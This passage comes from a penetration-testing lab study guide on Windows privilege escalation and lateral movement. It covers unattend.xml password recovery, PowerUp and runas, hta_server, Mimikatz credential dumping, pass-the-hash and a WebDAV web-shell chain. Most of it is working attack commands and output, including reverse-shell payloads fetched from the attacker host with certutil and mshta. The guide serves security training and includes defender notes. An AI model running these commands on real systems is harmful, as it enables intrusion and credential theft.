hand. They use the Unattended Windows Setup utility to roll out the same
image to many machines. That utility reads a configuration file that
contains the setup answers, including the Administrator account password,
so the installation can complete without a human.

If the file is left behind after installation, it is a credential file
sitting on disk in a readable location. The password may be base64
encoded, which is not encryption: anyone can decode it.

Analogy: a moving company leaves the keys to the new house taped inside
the front door frame, with a note that says "for the movers."

**The two file paths from the notes:**

- `C:\Windows\Panther\Unattend.xml`
- `C:\Windows\Panther\Autounattend.xml`

**How it works:**

1. You get a session on the target, even a low-privilege one, because
   `C:\Windows\Panther` is often world-readable.
2. You list the folder and look for `unattend.xml` or `autounattend.xml`.
3. You download the file.
4. You read the `<AutoLogon>` section. It contains `<Username>` and a
   `<Password><Value>` element.
5. You decode the value from base64.
6. You authenticate with the recovered password.

**Hands-on.** Tool: Meterpreter for file access, `certutil` on Windows for
download, `base64` on Kali for decoding, and `psexec.py` for the login.

Purpose: check your privileges on the target.

```bash
net user
whoami /priv
```

Sample output:

```text
C:\Users\student>net user

User accounts for \\PRIV-ESC
-------------------------------------------------------------------
Administrator            DefaultAccount           Guest
student                  WDAGUtilityAccount
The command completed successfully.

C:\Users\student>whoami /priv

PRIVILEGES INFORMATION
----------------------
Privilege Name                Description                    State
============================= ============================== ========
SeShutdownPrivilege           Shut down the system           Disabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Disabled
```

How to read it: `student` is a normal user with three privileges, none of
them useful for escalation. `whoami /privs` is a typo and returns an
error; the correct flag is `/priv`. The notes show both, which is a useful
reminder that Windows is strict about flag spelling.

Purpose: build a 64-bit payload and serve it over HTTP.

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.5.2 \
LPORT=1234 -f exe > payload.exe
python -m SimpleHTTPServer 80
```

Sample output:

```text
Payload size: 510 bytes
Final size of exe file: 7168 bytes

Serving HTTP on 0.0.0.0 port 80 ...
```

How to read it: `x64` matters here, because the target is 64-bit and a
32-bit payload limits what you can do later. `SimpleHTTPServer` is the
Python 2 module name. On Python 3 use `python3 -m http.server 80`.

Purpose: download the payload on the target with `certutil`.

```bash
cd Desktop
certutil -urlcache -f http://10.10.5.2/payload.exe payload.exe
```

Part-by-part:

| Part | Meaning |
|------|---------|
| `-urlcache` | Use the URL cache, which is the download mode |
| `-f` | Force the download, overwriting any cached copy |
| `http://...` | Source URL |
| `payload.exe` | Local file name to write |

Sample output:

```text
****  Online  ****
CertUtil: -URLCache command completed successfully.
```

How to read it: `completed successfully` means the file is on disk.
`certutil` is a signed Microsoft binary, so it often bypasses application
allow-listing that would block `powershell -c Invoke-WebRequest`.

Purpose: list the Panther folder and download the answer file.

```bash
ls C:\\Windows\\Panther
download unattend.xml
```

Sample output (abridged):

```text
Listing: C:\Windows\Panther
===============================================
  Mode              Size       Type  Name
  ----              ----       ----  ----
  40777/rwxrwxrwx   0          dir   Unattend
  100666/rw-rw-rw-  83991      fil   setupact.log
  100666/rw-rw-rw-  142        fil   setuperr.log
  100666/rw-rw-rw-  3519       fil   unattend.xml

meterpreter > download unattend.xml
[*] Downloaded 3.44 KiB of 3.44 KiB (100.0%)
```

How to read it: `unattend.xml` is 3,519 bytes and readable. The `Unattend`
directory next to it may contain more answer files. `setupact.log` is the
setup log, which sometimes contains the same password in clear text.

Purpose: read the AutoLogon section.

```bash
cat unattend.xml
```

Sample output (the relevant part):

```text
  <AutoLogon>
    <Password>
      <Value>QWRtaW5AMTIz</Value>
      <PlainText>false</PlainText>
    </Password>
    <Enabled>true</Enabled>
    <Username>administrator</Username>
  </AutoLogon>
```

How to read it: `<Username>administrator</Username>` tells you the account.
`<Value>QWRtaW5AMTIz</Value>` is the password in base64.
`<PlainText>false</PlainText>` confirms it is encoded, not clear text.

Purpose: decode the password.

```bash
base64 -d password.txt
```

Sample output:

```text
Admin@123
```

How to read it: `QWRtaW5AMTIz` decodes to `Admin@123`. The notes write the
value to `password.txt` first, then decode the file. You can also do
`echo QWRtaW5AMTIz | base64 -d`.

Purpose: log in with the recovered password.

```bash
psexec.py Administrator@10.2.27.165
```

Sample output:

```text
[*] Requesting shares on 10.2.27.165.....
[*] Found writable share ADMIN$
[*] Uploading file RqpvcxVy.exe
[*] Creating service AGcb on 10.2.27.165.....
[*] Starting service AGcb.....
Microsoft Windows [Version 10.0.17763.1457]

C:\Windows\system32>whoami
nt authority\system
```

How to read it: the password worked and PsExec gave SYSTEM. Note the typo
in the notes: the first attempt uses `Adminstrator@10.2.27.165`, which
fails with `STATUS_LOGON_FAILURE`. The second attempt spells it correctly
and succeeds. A misspelled username produces the same error as a wrong
password, so check the spelling before you change your wordlist.

**Useful variations:**

```bash
grep -i password unattend.xml
powershell -c "[Text.Encoding]::UTF8.GetString(\
[Convert]::FromBase64String('QWRtaW5AMTIz'))"
```

The first finds every password field quickly. The second decodes base64
without leaving PowerShell, which is useful when you only have a
PowerShell shell.

**Common mistakes and fixes:**

- Looking only in `C:\Windows\Panther`. Fix: also check
  `C:\Windows\System32\Sysprep`, `C:\unattend.xml`, and the root of the
  system drive.
- Assuming base64 is encryption. Fix: decode it.
- Using the wrong username case. Fix: Windows usernames are case
  insensitive, but a typo is still a typo.

**Worked example.** You land as `student` on `PRIV-ESC`. You list
`C:\Windows\Panther`, find `unattend.xml`, download it, read
`QWRtaW5AMTIz`, decode it to `Admin@123`, and run
`psexec.py Administrator@10.2.27.165`. You get SYSTEM.

**Lab question angle:** "What is the Administrator password on the
target?" The answer is the decoded base64 value from `unattend.xml`.

**Why it works and how defenders stop it:** setup automation needs the
password in the file, and the file is often not cleaned up. Defenders
delete the answer files after imaging, use Microsoft Deployment Toolkit
with per-machine passwords, and rotate the local Administrator password.

**Memory aid:** Panther holds the answer file, base64 holds the password.

### 3.28 PowerUp, runas, and hta_server

**In one line:** PowerUp finds local privilege escalation paths from
PowerShell, `runas` turns a discovered password into an administrator
shell, and `hta_server` turns that shell into Meterpreter.

**Theory in simple words.** PowerUp is part of PowerSploit, a collection
of PowerShell post-exploitation scripts. Its `Invoke-PrivescAudit`
function checks the host for common Windows misconfigurations: unquoted
service paths, weak service permissions, writable service binaries,
modifiable scheduled tasks, and writable PATH directories.

`runas` is a built-in Windows command that starts a program as another
user. If you have the password, `runas /user:administrator cmd` gives you
a command prompt as that user.

`hta_server` is a Metasploit module that hosts an HTML Application. When
the target opens the URL with `mshta.exe`, the HTA runs a PowerShell
payload and gives you a Meterpreter session.

**How it works:**

1. You land as a normal user with a PowerShell session.
2. You run `Invoke-PrivescAudit` and read the `ModifiablePath` results.
3. You find the Administrator password in a file, or decode it from
   `unattend.xml`.
4. You use `runas` to get an administrator command prompt.
5. You start `hta_server` on Kali and run `mshta.exe` with the URL on the
   target.
6. You catch the session and read the flag.

**Hands-on.** Tool: PowerSploit's `PowerUp.ps1`, then `runas`, then
Metasploit `hta_server`.

Purpose: run the privilege escalation audit.

```bash
cd .\Desktop\PowerSploit\Privesc\
ls
powershell -ep bypass
. .\PowerUp.ps1
Invoke-PrivescAudit
```

Part-by-part:

| Command | Meaning |
|---------|---------|
| `cd .\Desktop\PowerSploit\Privesc\` | Move to the PowerSploit privesc folder |
| `ls` | Confirm `PowerUp.ps1` is there |
| `powershell -ep bypass` | Start PowerShell with policy bypassed |
| `. .\PowerUp.ps1` | Dot-source it to load its functions |
| `Invoke-PrivescAudit` | Run the audit |

Sample output:

```text
    Directory: C:\Users\student\Desktop\PowerSploit\Privesc

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
10/27/2020  10:09 AM                   26768 Get-System.ps1
10/27/2020  10:09 AM                  600580 PowerUp.ps1
10/27/2020  10:09 AM                    1659 Privesc.psd1
10/27/2020  10:09 AM                      67 Privesc.psm1
10/27/2020  10:09 AM                    4569 README.md

PS C:\Users\student\Desktop\PowerSploit\Privesc> . .\PowerUp.ps1
PS C:\Users\student\Desktop\PowerSploit\Privesc> Invoke-PrivescAudit

ModifiablePath
--------------
\Users\student\AppData\Local\Microsoft\WindowsApps
```

How to read it: `ModifiablePath` lists directories the current user can
write to that are also in a service or application search path. A writable
directory in a privileged search path means you can plant a binary that a
service will run as SYSTEM. The screenshot ends at the first result; the
full audit usually prints several sections.

Purpose: decode the Administrator password in PowerShell.

```bash
$password='QWRtaW5AMTIz'
$password=[System.Text.Encoding]::UTF8.GetString(
[System.Convert]::FromBase64String($password))
echo $password
```

Sample output:

```text
Admin@123
```

How to read it: the first line stores the base64 string. The second
decodes it to UTF-8 text. The third prints it. This is the same decode as
block 3.27, done without leaving PowerShell.

Purpose: start a command prompt as Administrator.

```bash
runas.exe /user:administrator cmd
```

Part-by-part:

| Part | Meaning |
|------|---------|
| `/user:administrator` | Account to run as |
| `cmd` | Program to start |
| `/savecred` | Reuse a previously saved credential, if one exists |

Sample output:

```text
Enter the password for administrator:
Attempting to start cmd as user "PRIV-ESC\administrator" ...

Administrator: cmd (running as PRIV-ESC\administrator)
Microsoft Windows [Version 10.0.17763.1457]

C:\Windows\system32>whoami
priv-esc\administrator
```

How to read it: the window title changes to
`Administrator: cmd (running as PRIV-ESC\administrator)`, and `whoami`
confirms the new identity. `runas` opens a new window, so you must switch
to it. It does not elevate an existing shell.

Purpose: host the HTA payload.

```bash
msfconsole -q
use exploit/windows/misc/hta_server
exploit
```

Sample output:

```text
[*] No payload configured, defaulting to
    windows/meterpreter/reverse_tcp
[*] Exploit running as background job 0.
[*] Started reverse TCP handler on 10.10.31.2:4444
[*] Using URL: http://10.10.31.2:8080/Bn75UONL80NS.hta
[*] Server started.
```

How to read it: the module runs as a background job, so the console stays
usable. The URL is the payload. `10.10.31.2` is your Kali address in this
lab, and `8080` is the module's HTTP port.

Purpose: run the HTA on the target.

```bash
mshta.exe http://10.10.31.2:8080/Bn75UONL80NS.hta
```

Sample output on the Metasploit side:

```text
[*] 10.0.23.57    hta_server - Delivering Payload
[*] Sending stage (176198 bytes) to 10.0.23.57
[*] Meterpreter session 1 opened
    (10.10.31.2:4444 -> 10.0.23.57:49755) at 2024-07-18 11:03:36
```

How to read it: `Delivering Payload` means the target fetched the HTA.
`session 1 opened` is the Meterpreter session. The target address is
`10.0.23.57`, which is different from the earlier lab addresses because
this is a different lab instance.

Purpose: read the flag.

```bash
sessions -i 1
cd /
cd C:\\Users\\Administrator\\Desktop
dir
cat flag.txt
```

Sample output:

```text
meterpreter > dir
Listing: C:\Users\Administrator\Desktop
===============================================
  Mode              Size  Type  Last modified              Name
  ----              ----  ----  -------------              ----
  100666/rw-rw-rw-  282   fil   2020-10-27 15:14:30 +0530  desktop.ini
  100666/rw-rw-rw-  32    fil   2020-11-07 12:33:58 +0530  flag.txt

meterpreter > cat flag.txt
097ab83639dce0ab3429cb0349493f60
```

How to read it: `flag.txt` is 32 bytes, which is the length of an MD5
hash. `cat` prints the value. That value is the answer to the lab
question.

**Useful variations:**

```bash
Invoke-AllChecks
Get-UnquotedService
Write-UserAddMSI
```

`Invoke-AllChecks` runs every PowerUp check and prints a report.
`Get-UnquotedService` focuses on unquoted service paths.
`Write-UserAddMSI` generates an MSI that adds a user when run by an
administrator.

**Common mistakes and fixes:**

- Running `PowerUp.ps1` without dot-sourcing. Fix: use `. .\PowerUp.ps1`,
  with a space between the two dots and the path.
- Expecting `runas` to elevate the current window. Fix: it opens a new
  window; switch to it.
- Using someone else's HTA URL. Fix: the URL contains a random name, so
  copy the one your own `hta_server` printed.

**Worked example.** You land as `student`, run `Invoke-PrivescAudit`, and
see a writable WindowsApps path. You decode `QWRtaW5AMTIz` to `Admin@123`,
run `runas /user:administrator cmd`, type the password, and get an
administrator prompt. You start `hta_server`, run `mshta.exe` with the
URL, catch session 1, and read
`097ab83639dce0ab3429cb0349493f60`.

**Lab question angle:** "What is the flag on the Administrator desktop?"
The answer is the content of `flag.txt`. "Which PowerUp function runs the
full audit?" The answer is `Invoke-PrivescAudit`.

**Why it works and how defenders stop it:** PowerUp finds real
misconfigurations, `runas` is a legitimate feature, and `mshta` is a
signed Windows binary that runs script. Defenders remove users from the
administrators group, fix service permissions, block `mshta` via
application control, and rotate local passwords.

**Memory aid:** PowerUp finds it, `runas` uses it, `hta_server` weaponises
it.

### 3.29 Mimikatz and kiwi: Dumping Credentials

**In one line:** Mimikatz reads clear-text passwords, hashes, and Kerberos
tickets out of LSASS memory, and kiwi is the Meterpreter extension that
runs it inside a session.

**Theory in simple words.** Mimikatz was written by Benjamin Delpy
(`@gentilkiwi`). It extracts credentials from memory, specifically from
the `lsass.exe` process, where Windows caches hashes and sometimes
clear-text passwords. It needs elevated privileges, because reading
another process's memory requires `SeDebugPrivilege`.

You have two ways to use it: upload the pre-compiled `mimikatz.exe`, or
load the `kiwi` extension in Meterpreter. kiwi is easier because it runs
inside the session and needs no upload.

Analogy: LSASS is the security office where the guards keep a copy of
every key. Mimikatz is the photocopier.

**How it works:**

1. Get a session as Administrator or SYSTEM.
2. Migrate into `lsass.exe` if you are not already SYSTEM.
3. Load `kiwi`, or upload `mimikatz.exe`.
4. Run `creds_all` for a summary, or the specific commands for SAM, LSA
   secrets, and logon passwords.
5. Read the hashes and clear-text passwords.
6. Use them for pass-the-hash or for logging in elsewhere.

**Hands-on.** Tool: the `kiwi` Meterpreter extension, plus the standalone
`mimikatz.exe` at
`/usr/share/windows-resources/mimikatz/x64/mimikatz.exe`.

Purpose: get a session and become SYSTEM.

```bash
use exploit/windows/http/badblue_passthru
set RHOSTS 10.2.18.199
exploit
getuid
pgrep lsass
migrate 788
getuid
```

Sample output:

```text
[*] Started reverse TCP handler on 10.10.5.2:4444
[*] Trying target BadBlue EE 2.7 Universal...
[*] Sending stage (175174 bytes) to 10.2.18.199
[*] Meterpreter session 1 opened

meterpreter > getuid
Server username: ATTACKDEFENSE\Administrator

meterpreter > pgrep lsass
788
meterpreter > migrate 788
[*] Migrating from 5108 to 788...
[*] Migration completed successfully.

meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

How to read it: `ATTACKDEFENSE\Administrator` is already powerful, but
migrating into `lsass.exe` gives SYSTEM, which is required for some
credential operations. `pgrep lsass` returns the PID, and `migrate` moves
your session into that process.

**The same chain in a different lab.** Page 70 shows the same BadBlue
exploit against `demo.ine.local`, which resolves to `10.5.19.235`, from an
attacker at `10.10.47.3`. The session lands as
`ATTACKDEFENSE\Administrator`, `getprivs` shows the full 24-privilege set
including `SeDelegateSessionUserImpersonatePrivilege`, and the migration
uses the name form `migrate -N lsass.exe` instead of a PID. The lesson is
that the technique is identical across labs; only the addresses and the
process-selection style change.

Purpose: load kiwi.

```bash
load kiwi
```

Sample output:

```text
Loading extension kiwi...
  .#####.   mimikatz 2.2.0 20191125 (x64/windows)
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi`
 ## \ / ##       > http://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX
  '#####'        > http://pingcastle.com / http://mysmartlogon.com
Success.
```

How to read it: `Success.` means the extension is loaded. The banner
confirms the mimikatz version and that it is the x64 build.

Purpose: dump every credential type in one command.

```bash
creds_all
```

Sample output:

```text
[+] Running as SYSTEM
[*] Retrieving all credentials

msv credentials
===============

Username        Domain           NTLM
--------        ------           ----
Administrator   ATTACKDEFENSE    e3c61a68f1b89ee6c8ba9507378dc88d

wdigest credentials
===================

Username        Domain           Password
--------        ------           --------
(null)          (null)           (null)
ATTACKDEFENSE$  WORKGROUP        (null)
Administrator   ATTACKDEFENSE    (null)

kerberos credentials
====================

Username        Domain           Password
--------        ------           --------
(null)          (null)           (null)
Administrator   ATTACKDEFENSE    (null)
attackdefense$  WORKGROUP        (null)
```

How to read it:

- `msv credentials` is the NTLM hash store. This is the value you use for
  pass-the-hash.
- `wdigest credentials` would hold clear-text passwords if WDigest were
  enabled. On modern Windows it is disabled, so the values are `(null)`.
  On older Windows, this section is where clear text appears.
- `kerberos credentials` holds tickets and, sometimes, passwords. `(null)`
  here means no cached clear text.
- `ATTACKDEFENSE$` is the computer account, not a user.

Purpose: dump the SAM database.

```bash
lsa_dump_sam
```

Sample output:

```text
[+] Running as SYSTEM
[*] Dumping SAM
Domain  : ATTACKDEFENSE
SysKey  : 377af0de68bdc918d22c57a263d38326
Local SID : S-1-5-21-3688751335-3073641799-161370460
SAMKey  : 858f5bda5c99e45094a6a1387241a33d

RID  : 000001f4 (500)
User : Administrator
  Hash NTLM: e3c61a68f1b89ee6c8ba9507378dc88d

RID  : 000001f5 (501)
User : Guest

RID  : 000001f7 (503)
User : DefaultAccount

RID  : 000001f8 (504)
User : WDAGUtilityAccount
  Hash NTLM: 58f8e0214224aebc2c5f82fb7cb47ca1

RID  : 000003f0 (1008)
User : student
  Hash NTLM: bd4ca1fbe028f3c5066467a7f6a73b0b
```

How to read it:

- `SysKey` and `SAMKey` are the keys used to decrypt the SAM. They are
  printed so you can decrypt the database offline.
- `Local SID` is the machine's security identifier. The RID is the last
  part, and RID 500 is always the built-in Administrator.
- `RID 500` is Administrator. `501` is Guest, which has no hash because it
  is disabled. `503` is DefaultAccount. `504` is WDAGUtilityAccount, used
  by Windows Defender Application Guard.
- `1008` is `student`, a normal local account.
- The hashes are the values you feed to pass-the-hash or to a cracker.

Purpose: dump LSA secrets.

```bash
lsa_dump_secrets
```

Sample output (abridged):

```text
[+] Running as SYSTEM
[*] Dumping LSA secrets
Domain  : ATTACKDEFENSE
SysKey  : 377af0de68bdc918d22c57a263d38326

Local name  : ATTACKDEFENSE ( S-1-5-21-3688751335-3073641799-161370460 )
Domain name : WORKGROUP

Policy subsystem is : 1.18
LSA Key(s) : 1, default {47980b9c-8bd1-89c9-bfb5-0c4fca25e625}

Secret  : DPAPI_SYSTEM
cur/hex : 01 00 00 00 34 5e 65 80 f9 04 a4 8c a5 0e 6c 74 ...
full: 345e6580f904a48ca50e6c746cd2c3b88e7acac3a33b0e6e...

Secret  : NL$KM
cur/hex : 8d d2 8e 67 54 58 89 b1 c9 53 b9 5b 46 a2 b3 66 ...
```

How to read it:

- `DPAPI_SYSTEM` is the key that protects user secrets such as saved
  browser passwords and encrypted files. With this key you can decrypt
  those secrets offline.
- `NL$KM` is the key used for cached domain credentials. It matters on
  domain-joined hosts.
- `Policy subsystem is : 1.18` is the LSA policy version.
- The long hex values are truncated here for width. The tool prints them
  in full.

**The standalone mimikatz path.**

Purpose: upload and run mimikatz from a shell.

```bash
cd C:\\
mkdir Temp
cd Temp
upload /usr/share/windows-resources/mimikatz/x64/mimikatz.exe
shell
.\mimikatz.exe
```

Sample output:

```text
[*] Uploaded 1.25 MiB of 1.25 MiB (100.0%)
Process 1872 created.
Channel 2 created.

C:\Temp>.\mimikatz.exe

  .#####.   mimikatz 2.2.0 (x64) ...
mimikatz #
```

How to read it: the `mimikatz #` prompt means it is running. The first
command to run is always `privilege::debug`, which enables
`SeDebugPrivilege`. The notes show `Privilege '20' OK`, which is that
step succeeding.

Purpose: dump the SAM and the LSA secrets with mimikatz.

```bash
privilege::debug
lsadump::sam
lsadump::secrets
sekurlsa::logonpasswords
```

Sample output (abridged):

```text
Privilege '20' OK

mimikatz # lsadump::sam
Domain : ATTACKDEFENSE
SysKey : 377af0de68bdc918d22c57a263d38326
Local SID : S-1-5-21-3688751335-3073641799-161370460
SAMKey : 858f5bda5c99e45094a6a1387241a33d

RID  : 000001f4 (500)
User : Administrator
  Hash NTLM: e3c61a68f1b89ee6c8ba9507378dc88d

Supplemental Credentials:
* Primary:Kerberos-Newer-Keys *
    Default Salt : ATTACKDEFENSEAdministrator
    Default Iterations : 4096
        aes256_hmac (4096) : f566d48c0c62f88d997e9e56b52eed16...
        aes128_hmac (4096) : bf0ca9e206e82ce481c818070bef0855
        des_cbc_md5 (4096) : 6d570d08df8979fe
```

How to read it: `lsadump::sam` gives the same hashes as `lsa_dump_sam`,
plus `Supplemental Credentials`, which are the Kerberos keys derived from
the password. Those keys are useful for forging tickets, which is beyond
this module but worth recognizing.

```text
mimikatz # sekurlsa::logonpasswords

Authentication Id : 0 ; 59099 (00000000:0000e6db)
Session           : Interactive from 1
User Name         : DWM-1
Domain            : Window Manager
SID               : S-1-5-90-0-1

        msv :
        tspkg :
        wdigest :
         * Username : ATTACKDEFENSE$
         * Domain   : WORKGROUP
         * Password : (null)
```

How to read it: `sekurlsa::logonpasswords` lists every logon session in
memory. `DWM-1` is the Desktop Window Manager account, which is a system
account, not a person. The `wdigest` section shows `(null)` because
WDigest is disabled. On older Windows, this is where you would see
clear-text passwords.

**Useful variations:**

```bash
creds_msv
creds_wdigest
creds_kerberos
kiwi_cmd "sekurlsa::logonpasswords"
```

`creds_msv` shows only NTLM hashes. `creds_wdigest` shows only WDigest
clear text. `kiwi_cmd` runs any raw mimikatz command from Meterpreter,
which is how you reach commands kiwi does not wrap.

**Common mistakes and fixes:**

- Running mimikatz without `privilege::debug`. Fix: run it first, and
  check for `Privilege '20' OK`.
- Running from a 32-bit session against a 64-bit LSASS. Fix: migrate to a
  64-bit process first.
- Expecting clear-text passwords on Windows 10 or Server 2019. Fix:
  WDigest is disabled by default, so you get hashes, not passwords.

**Worked example.** You exploit BadBlue on `10.2.18.199`, migrate into
`lsass.exe` to become SYSTEM, load kiwi, run `creds_all` and get the
Administrator NTLM hash, run `lsa_dump_sam` and get the full account list
with hashes, then run `lsa_dump_secrets` for the DPAPI key. You now have
everything you need for pass-the-hash.

**Lab question angle:** "What is the NTLM hash of the Administrator
account?" The answer is the value in the `msv credentials` or
`lsa_dump_sam` output. "Which command dumps every credential type at
once?" The answer is `creds_all`.

**Why it works and how defenders stop it:** Windows caches credentials in
LSASS so single sign-on works, and any process with `SeDebugPrivilege`
can read another process's memory. Defenders enable Credential Guard,
disable WDigest, restrict `SeDebugPrivilege`, and monitor LSASS access
with endpoint detection.

**Memory aid:** Migrate to LSASS, load kiwi, `creds_all`, `lsa_dump_sam`.

### 3.30 Pass-the-Hash

**In one line:** Pass-the-hash uses a stolen NTLM hash to authenticate
over SMB or WinRM without ever cracking it, because the protocol accepts
the hash itself as proof.

**Theory in simple words.** In block 3.10 you saw that SMB uses
challenge-response: the server sends a random string, the client encrypts
it with the hash of the password, and the server compares. The password is
never sent. That means the hash is the credential. If you have the hash,
you can answer the challenge, and you never need to know the password.

Analogy: the guard asks for the answer to a riddle. You do not need to
know why the answer is what it is. You only need the answer.

**How it works:**

1. Dump the NTLM hash of a local administrator from one host.
2. Find another host where the same account and password exist, which is
   common when images are cloned.
3. Authenticate with the hash instead of the password.
4. Get a session, then repeat.

**The tools from the notes:**

- Metasploit `exploit/windows/smb/psexec` with `SMBPass` set to the hash.
- `crackmapexec smb` with `-H`.
- `smbclient` with the recovered password, once you have it.

**Hands-on.** Tool: Metasploit psexec with the `Native upload` target.

Purpose: pass the hash with Metasploit.

```bash
use exploit/windows/smb/psexec
set RHOSTS 10.2.28.132
set SMBUser Administrator
set SMBPass e3c61a68f1b89ee6c8ba9507378dc88d
set target Native\ upload
exploit
```

Part-by-part:

| Part | Meaning |
|------|---------|
| `SMBUser` | Account name, here `Administrator` |
| `SMBPass` | The NT hash, used in place of a password |
| `target Native\ upload` | Upload a native binary, not PowerShell |
| `LPORT` | Your listener port, here 4422 |

Sample output:

```text
[*] Started reverse TCP handler on 10.10.5.2:4422
[*] 10.2.28.132:445 - Connecting to the server...
[*] 10.2.28.132:445 - Authenticating to 10.2.28.132:445 as user
    'Administrator'...
[!] 10.2.28.132:445 - peer_native_os is only available with SMB1
    (current version: SMB3)
[*] 10.2.28.132:445 - Uploading payload... wbULPeQK.exe
[*] 10.2.28.132:445 - Created \wbULPeQK.exe...
[*] Sending stage (175174 bytes) to 10.2.28.132
[+] 10.2.28.132:445 - Service started successfully...
[*] 10.2.28.132:445 - Deleting \wbULPeQK.exe...
[*] Meterpreter session 2 opened
    (10.10.5.2:4422 -> 10.2.28.132:50091) at 2021-12-31 04:32:35
```

How to read it: `Authenticating ... as user 'Administrator'` with no
password prompt means the hash worked. `peer_native_os is only available
with SMB1` is a `[!]` warning, not an error: the module wanted the remote
OS name, which SMB3 does not provide. `Service started successfully` and
`session 2 opened` are the success lines.

Purpose: pass the hash with crackmapexec.

```bash
crackmapexec smb 10.2.28.132 -u Administrator \
-H "e3c61a68f1b89ee6c8ba9507378dc88d"
```

Part-by-part:

| Part | Meaning |
|------|---------|
| `smb` | Protocol module |
| `10.2.28.132` | Target address |
| `-u Administrator` | Username |
| `-H <hash>` | NT hash instead of a password |
| `-x "<cmd>"` | Command to run after authentication |

Sample output:

```text
10.2.28.132  445  ATTACKDEFENSE  Windows 10.0 Build 17763 x64
(name:ATTACKDEFENSE) (domain:AttackDefense) (signing:False) (SMBv1:False)
10.2.28.132  445  ATTACKDEFENSE  [+] AttackDefense\Administrator
e3c61a68f1b89ee6c8ba9507378dc88d (Pwn3d!)
```

How to read it: the first line is host metadata: OS build, computer name,
domain, whether SMB signing is required, and whether SMBv1 is enabled.
`(signing:False)` means signing is not required, which is what makes
pass-the-hash practical. `(Pwn3d!)` confirms administrative access.

Purpose: read files from the administrative share with smbclient.

```bash
smbclient //target2.ine.local/C$ -U administrator
ls
cd Users/Administrator/Desktop
ls
get flag4.txt
exit
cat flag4.txt
```

Sample output (abridged):

```text
smb: \> ls
  flag3.txt                          A     34  Sat Nov 14 17:09:54 2026
  pagefile.sys                      AHS 2013265920  Sat Nov  7 17:07:13 2026
  PerfLogs                            D        0  Wed May 13 23:28:09 2020
  Program Files                      DR        0  Sat Nov  7 13:17:23 2020
  Users                              DR        0  Wed Jan  1 14:00:24 2025
  Windows                             D        0  Wed Jan  1 13:50:49 2025

smb: \> cd Users/Administrator/Desktop
smb: \Users\Administrator\Desktop\> ls
  desktop.ini                      AHS      282  Wed Jan  1 14:00:35 2025
  flag4.txt                           A     34  Sat Nov 14 17:09:54 2026

smb: \Users\Administrator\Desktop\> get flag4.txt
getting file \Users\Administrator\Desktop\flag4.txt of size 34

root@INE:~# cat flag4.txt
bf0e19c436394ece965cc73f16a195a5
```

How to read it:

- `C$` is the administrative share for the whole `C:` drive. Only
  administrators can mount it.
- `flag3.txt` is in the root of `C:`. `flag4.txt` is on the Administrator
  desktop.
- `cd Users/Administrator/Desktop` uses forward slashes, which smbclient
  accepts. `cd C:` fails with `NT_STATUS_OBJECT_NAME_INVALID`, because you
  are already inside `C$`.
- `get` downloads the file, and `cat` on Kali prints it.

> **TRAP:** `smbclient //host/administrator -U administrator` fails with
> `NT_STATUS_BAD_NETWORK_NAME`. That is a share name, not a user folder.
> Use `C$` or `ADMIN$` for administrative access.

**Useful variations:**

```bash
crackmapexec smb 10.2.28.132 -u Administrator -H <hash> -x "ipconfig"
crackmapexec smb 10.2.28.132 -u Administrator -H <hash> --sam
crackmapexec winrm 10.2.28.132 -u Administrator -H <hash> -x whoami
```

`-x` runs a command. `--sam` dumps the SAM remotely. The WinRM variant
passes the hash over WinRM instead of SMB, which matters when 445 is
filtered but 5985 is open.

**Common mistakes and fixes:**

- Using the LM hash instead of the NT hash. Fix: the NT hash is the second
  value in an `LM:NT` pair.
- Forgetting that the account must exist on the target with the same
  password. Fix: pass-the-hash only works where the credential is valid.
- Assuming `(Pwn3d!)` means SYSTEM. Fix: it means administrative. Migrate
  or use PsExec to reach SYSTEM.

**Worked example.** You dump the Administrator hash
`e3c61a68f1b89ee6c8ba9507378dc88d` from `10.2.18.199`. You find
`10.2.28.132` in the same subnet with 445 open. You run
`crackmapexec smb 10.2.28.132 -u Administrator -H <hash>` and get
`(Pwn3d!)`. You then run Metasploit psexec with the same hash and get a
Meterpreter session, and finally mount `C$` with smbclient to read
`flag3.txt` and `flag4.txt`.

**Lab question angle:** "What is the content of `flag4.txt`?" The answer
is `bf0e19c436394ece965cc73f16a195a5`, read from the Administrator desktop
over the `C$` share. "Which flag is in the root of `C:`?" The answer is
`flag3.txt`.

**Why it works and how defenders stop it:** NTLM authentication accepts
the hash as proof, and cloned images reuse local administrator passwords.
Defenders use unique local administrator passwords (LAPS), enable
Credential Guard, require SMB signing, disable NTLM where possible, and
segment networks.

**Memory aid:** The hash is the password. Do not crack it, use it.

## 4. Chained Scenarios

Three mini-engagements. Each one chains several blocks. Commands are shown
in order with a one-line reason, and a pointer to the block that explains
them fully. Nothing is re-explained here.

### Scenario A: WebDAV to a Web Shell to a Flag

**Goal:** get command execution on an IIS server through WebDAV, then find
a flag on disk.

**Starting point:** one IP, `10.2.17.124`, and nothing else.

```bash
nmap -sV -sC 10.2.17.124
```

Reason: identify the web server and its allowed methods. The method list
shows `PROPFIND`, which means WebDAV (see 3.5).

```bash
nmap -sV -p 80 --script=http-enum 10.2.17.124
```

Reason: find the WebDAV path. The result is `/webdav/` with 401 (see 3.5).

```bash
hydra -L /usr/share/wordlists/metasploit/common_users.txt \
-P /usr/share/wordlists/metasploit/common_passwords.txt \
10.2.17.124 http-get /webdav/
```

Reason: Basic auth is brute-forceable. If the lists miss, try a known
username with a short list (see 3.6).

```bash
davtest -auth bob:password_123321 -url http://10.2.17.124/webdav
```

Reason: confirm the credentials work and that `.asp` uploads and executes
(see 3.7).

```bash
cadaver http://10.2.17.124/webdav
put /usr/share/webshells/asp/webshell.asp
```

Reason: upload a command execution shell. The remote path is
`/webdav/webshell.asp` (see 3.8).

```bash
curl "http://10.2.17.124/webdav/webshell.asp?cmd=whoami"
```

Reason: confirm execution and record the identity. If it returns
`nt authority\system`, you already have the highest privilege.

```bash
curl "http://10.2.17.124/webdav/webshell.asp?cmd=dir+C:\\"
curl "http://10.2.17.124/webdav/webshell.asp?cmd=type+C:\\flag.txt"
```

Reason: look for the flag. Common locations are `C:\`, the Administrator
desktop, and `C:\inetpub\wwwroot`.

**What you write down:** the WebDAV path, the credential, the web shell
